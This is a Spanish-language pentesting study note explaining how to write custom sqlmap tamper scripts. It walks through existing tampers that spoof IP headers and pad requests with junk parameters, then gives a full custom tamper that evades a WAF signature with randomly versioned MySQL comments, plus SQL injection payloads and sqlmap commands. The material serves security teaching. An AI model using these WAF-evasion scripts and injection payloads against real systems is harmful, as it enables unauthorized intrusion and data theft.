---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Escribir un tamper propio de principio a fin: el contrato tamper(payload, **kwargs), los hints de prepend/append, las cabeceras y los doctests de validación"
Fecha de actualización: 2026-12-14
Nota previa: "[[06 - Bypass de protecciones web con SQLMap]]"
Nota siguiente: "[[08 - Segundo orden y flujos multi-paso]]"
Area: "[[SQLMap.base|SQLMap]]"
---

Los 85 tampers del catálogo cubren los filtros genéricos. Contra una regla a medida —o contra un WAF cloud con el CRS en paranoia alta— no sirven, y <mark style="background: #FF5582A6;">la única salida real es escribir el tuyo</mark>. Es, con diferencia, la capacidad que más separa a un operador de un usuario de sqlmap, y es sorprendentemente barata: un tamper son veinte líneas de Python con un contrato muy pequeño.

# El contrato

Un tamper es un módulo Python con tres elementos. sqlmap lo carga por introspección (`lib/core/option.py`), así que las firmas no son negociables:

```python
#!/usr/bin/env python

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL          # LOWEST -100 · LOWER -50 · LOW -10 · NORMAL 0 · HIGH 10 · HIGHER 50 · HIGHEST 100

def dependencies():
    pass                                 # se ejecuta al cargar: avisos o comprobaciones previas

def tamper(payload, **kwargs):
    """Descripción de una línea — es lo que muestra --list-tampers"""
    return payload
```

Tres reglas que cuestan una tarde si no se saben:

1. <mark style="background: #ADCCFFA6;">La función **debe** llamarse `tamper` y aceptar `payload` y `**kwargs`</mark>. sqlmap comprueba la firma con `inspect.signature` y exige literalmente ambos nombres; un `def tamper(p)` se ignora en silencio.
2. `__priority__` debe ser un entero. Si falta, se asume `NORMAL`; si es de otro tipo, sqlmap avisa y usa `NORMAL`.
3. <mark style="background: #FF5582A6;">Para cargarlo desde una ruta propia, el directorio tiene que contener un `__init__.py` vacío</mark>, o sqlmap se niega con un error explícito. Es el fallo nº 1 al escribir el primero.

```shell-session
$ mkdir -p ~/tampers && touch ~/tampers/__init__.py
$ sqlmap -r req.txt --tamper=~/tampers/mitamper.py -v 3
```

# Qué puede tocar un tamper: los `kwargs`

Aquí está la parte que casi nadie conoce. `lib/request/connect.py` invoca cada tamper así:

```python
payload = function(payload=payload, headers=auxHeaders, delimiter=delimiter, hints=hints)
```

De modo que un tamper puede hacer **cuatro cosas distintas**, no solo transformar texto:

| Vía | Efecto |
| - | - |
| Valor de retorno | Transformar el payload (el caso habitual) |
| `kwargs["headers"]` | **Añadir o modificar cabeceras HTTP** de la petición |
| `kwargs["hints"][HINT.PREPEND]` | Insertar datos crudos **antes** del valor del parámetro |
| `kwargs["hints"][HINT.APPEND]` | Insertarlos **después** |

El diccionario `hints` es **compartido entre todos los tampers de la cadena**, por diseño: encadenar `luanginx,space2comment` funciona precisamente porque el segundo no pisa el `HINT.PREPEND` del primero.

## Ejemplo 1: el tamper que no toca el payload

`tamper/xforwardedfor.py` devuelve el payload intacto y trabaja solo sobre cabeceras:

```python
def tamper(payload, **kwargs):
    headers = kwargs.get("headers", {})
    headers["X-Forwarded-For"] = randomIP()
    headers["X-Real-Ip"] = randomIP()
    headers["CF-Connecting-IP"] = randomIP()
    headers["Via"] = "1.1 Chrome-Compression-Proxy"
    headers["CF-IPCountry"] = random.sample(('GB', 'US', 'FR', ...), 1)[0]
    return payload
```

<mark style="background: #8000E1A6;">Es evasión de la capa de reputación, no de la de firmas</mark>: aleatoriza la IP aparente en cada petición para que el *rate limiting* por origen y el geobloqueo no se acumulen. Funciona solo si el WAF confía en esas cabeceras — cosa que, sorprendentemente, muchos despliegues mal configurados hacen.

## Ejemplo 2: el tamper que explota un límite de implementación

`tamper/luanginx.py` es la pieza más elegante del catálogo. Dos líneas útiles:

```python
hints[HINT.PREPEND] = delimiter.join(
    "%s=" % "".join(random.sample(string.ascii_letters + string.digits, 2))
    for _ in xrange(500))
return payload
```

Antepone **500 parámetros basura** (`34=&Xe=&90=&...`) al parámetro real. <mark style="background: #FFB86CA6;">El payload no se modifica en absoluto: lo que se ataca es la implementación del WAF</mark>, porque los WAF basados en Lua-Nginx (Cloudflare entre ellos, según la investigación referenciada en el propio script) no procesan más de 100 parámetros. El parámetro 501 llega al backend sin inspeccionar.

Esto es el arquetipo del bypass profesional: no se ofusca el ataque, se encuentra un límite de recursos en el inspector.

## Ejemplo 3: transformación consciente del contexto

`space2comment` parece trivial pero no lo es — lleva una máquina de estados que rastrea si está dentro de comillas simples o dobles, para **no** romper los literales del payload:

```python
for i in xrange(len(payload)):
    elif payload[i] == '\'' and (i == 0 or payload[i - 1] != '\\'):
        quote = not quote
    elif payload[i] == " " and not doublequote and not quote:
        retVal += "/**/"
        continue
```

<mark style="background: #FFB8EBA6;">La lección: una sustitución ciega con `str.replace()` rompe los payloads que contienen cadenas con espacios</mark>. Cualquier tamper serio tiene que respetar el contexto léxico de SQL.

# Escribir uno de cero: caso real

**Situación**: MySQL detrás de un WAF con una regla propia que bloquea el literal `/*!50000` (firma habitual contra `modsecurityversioned` y `versionedkeywords`), pero que **no** entiende que MySQL acepta cualquier número de versión de cinco dígitos en un comentario ejecutable. El catálogo no cubre este caso: `versionedkeywords` usa `/*!KEYWORD*/` sin versión y `modsecurityversioned` usa el `00000` fijo.

**Solución**: envolver cada palabra reservada en un comentario versionado con número **aleatorio pero siempre inferior a la versión real del servidor** (condición para que MySQL ejecute el contenido del comentario).

```python
#!/usr/bin/env python

"""
Tamper propio: comentario versionado MySQL con número de versión aleatorio.
"""

import random
import re

from lib.core.data import kb
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHER

def dependencies():
    from lib.core.common import singleTimeWarnMessage
    from lib.core.enums import DBMS
    singleTimeWarnMessage("el tamper 'randomversioned' solo tiene sentido contra %s" % DBMS.MYSQL)

def tamper(payload, **kwargs):
    """
    Envuelve cada palabra reservada en un comentario versionado de MySQL con version aleatoria

    Requirement:
        * MySQL

    Notes:
        * Evade firmas ancladas al literal '/*!50000' manteniendo la ejecucion del comentario

    >>> random.seed(0); kb.keywords = set(['SELECT', 'UNION'])
    >>> tamper('1 UNION SELECT NULL')
    '1 /*!30091UNION*/ /*!30091SELECT*/ NULL'
    """

    if not payload:
        return payload

    version = "%05d" % random.randint(10000, 40000)   # < version real del servidor

    def process(match):
        word = match.group("word")
        if word.upper() in kb.keywords:
            return match.group().replace(word, "/*!%s%s*/" % (version, word))
        return match.group()

    return re.sub(r"(?:^|(?<=\W))(?P<word>[A-Za-z_]+)(?=[^\w(]|\Z)", process, payload)
```

Puntos de diseño que importan:

- **`kb.keywords`** es el conjunto global de palabras reservadas de SQL que sqlmap mantiene. Reutilizarlo evita mantener una lista propia y cubre keywords que no habías pensado.
- La expresión regular `(?:^|(?<=\W))(?P<word>[A-Za-z_]+)(?=[^\w(]|\Z)` está copiada de `versionedkeywords` a propósito: el `(?=[^\w(]|\Z)` **excluye las llamadas a función** (una palabra seguida de `(` no se envuelve), porque `/*!50000CONCAT*/(...)` rompe la sintaxis.
- `__priority__ = HIGHER` porque debe aplicarse **antes** que los tampers de espacios: si `space2comment` ya convirtió los espacios en `/**/`, la expresión de palabras no casa igual.
- `dependencies()` deja un aviso una sola vez si el motor no es MySQL, en lugar de fallar en silencio.

# Validar antes de lanzarlo contra el objetivo

El docstring con `>>>` no es decorativo: <mark style="background: #FF5582A6;">todos los tampers del repositorio llevan **doctests**, y es el contrato de pruebas de facto</mark>. Fijar la semilla (`random.seed(0)`) hace reproducible la salida aleatoria.

```shell-session
$ python -m doctest -v ~/tampers/randomversioned.py
```

Y la validación real, contra el objetivo, con verbosidad 3 para ver el payload transformado antes de que salga:

```shell-session
$ sqlmap -r req.txt --tamper=~/tampers/randomversioned.py --technique=B -v 3 --proxy=http://127.0.0.1:8080
[PAYLOAD] 1 /*!23917AND*/ 7412=7412
```

> [!important]+
> Flujo profesional completo, en orden: (1) confirmas a mano en Repeater **qué** construcción bloquea el WAF, aislando el payload mínimo; (2) escribes la transformación mínima que la evita y la pruebas a mano; (3) la encapsulas en un tamper con su doctest; (4) la lanzas con `-v 3` y `--proxy` para verificar que lo que sale es lo que esperabas. <mark style="background: #8000E1A6;">Invertir el orden —probar tampers del catálogo a ver cuál suena— es ruido puro</mark> y en un objetivo con alerting es cómo te bloquean la IP.

# Los otros dos hooks: `--preprocess` y `--postprocess`

Menos conocidos y más potentes, porque no se limitan al payload:

| Opción | Momento | Uso típico |
| - | - | - |
| `--preprocess=script.py` | Antes de enviar la **petición completa** | Firmar la petición, recalcular un nonce, cifrar el cuerpo |
| `--postprocess=script.py` | Al recibir la **respuesta** | Descifrar un cuerpo cifrado, desenvolver un JSON anidado, normalizar antes de la comparación booleana |

<mark style="background: #FFB86CA6;">`--postprocess` resuelve el caso que tumba a sqlmap más a menudo en APIs modernas</mark>: la respuesta viene cifrada o envuelta, así que la comparación `TRUE`/`FALSE` no ve diferencia alguna. Un postproceso que descifre y deje el texto plano devuelve el oráculo al juego sin tocar nada más.

Con la evasión resuelta quedan los flujos que sqlmap no ve de una sola petición: [[08 - Segundo orden y flujos multi-paso]].

> [!info]+ Fuentes
> - Contrato de carga, introspección de firma, `__priority__` y el requisito del `__init__.py`: `lib/core/option.py` (`_setTamperFunctions`). Invocación con `headers`/`delimiter`/`hints`: `lib/request/connect.py`. Enumeraciones `PRIORITY` y `HINT`: `lib/core/enums.py`.
> - Tampers citados: `tamper/xforwardedfor.py`, `tamper/luanginx.py`, `tamper/space2comment.py`, `tamper/versionedkeywords.py`. Repositorio [sqlmapproject/sqlmap](https://github.com/sqlmapproject/sqlmap) `1.10.12.28`, consultado 2026-12-14.
